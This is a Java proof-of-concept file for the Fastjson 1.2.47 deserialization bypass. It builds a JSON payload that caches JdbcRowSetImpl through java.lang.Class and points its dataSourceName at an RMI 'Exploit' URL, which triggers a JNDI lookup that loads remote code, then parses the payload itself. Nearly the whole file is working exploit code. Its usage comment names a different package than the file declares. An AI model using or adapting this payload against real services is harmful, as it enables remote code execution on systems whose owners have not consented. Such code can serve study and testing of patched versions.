package com.nk7.demo;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.Feature;

/**
 * 博客「1.2.47 java.lang.Class + val 缓存」链，默认可不开启 AutoType。
 * <p>
 * 使用：mvn -q exec:java -Dexec.mainClass=com.wuya.demo.Poc147 -Pfv-147
 */
public class Poc147 {

    public static void main(String[] args) {
        String rmi = args.length > 0 ? args[0] : "rmi://127.0.0.1:1099/Exploit";
        String payload = "{\n"
                + "  \"a\": {\n"
                + "    \"@type\": \"java.lang.Class\",\n"
                + "    \"val\": \"com.sun.rowset.JdbcRowSetImpl\"\n"
                + "  },\n"
                + "  \"b\": {\n"
                + "    \"@type\": \"com.sun.rowset.JdbcRowSetImpl\",\n"
                + "    \"dataSourceName\": \"" + rmi + "\",\n"
                + "    \"autoCommit\": true\n"
                + "  }\n"
                + "}";
        System.out.println(payload);
        Object obj = JSON.parseObject(payload, Object.class, Feature.SupportNonPublicField);
        System.out.println("done, root type: " + (obj != null ? obj.getClass().getName() : "null"));
    }
}
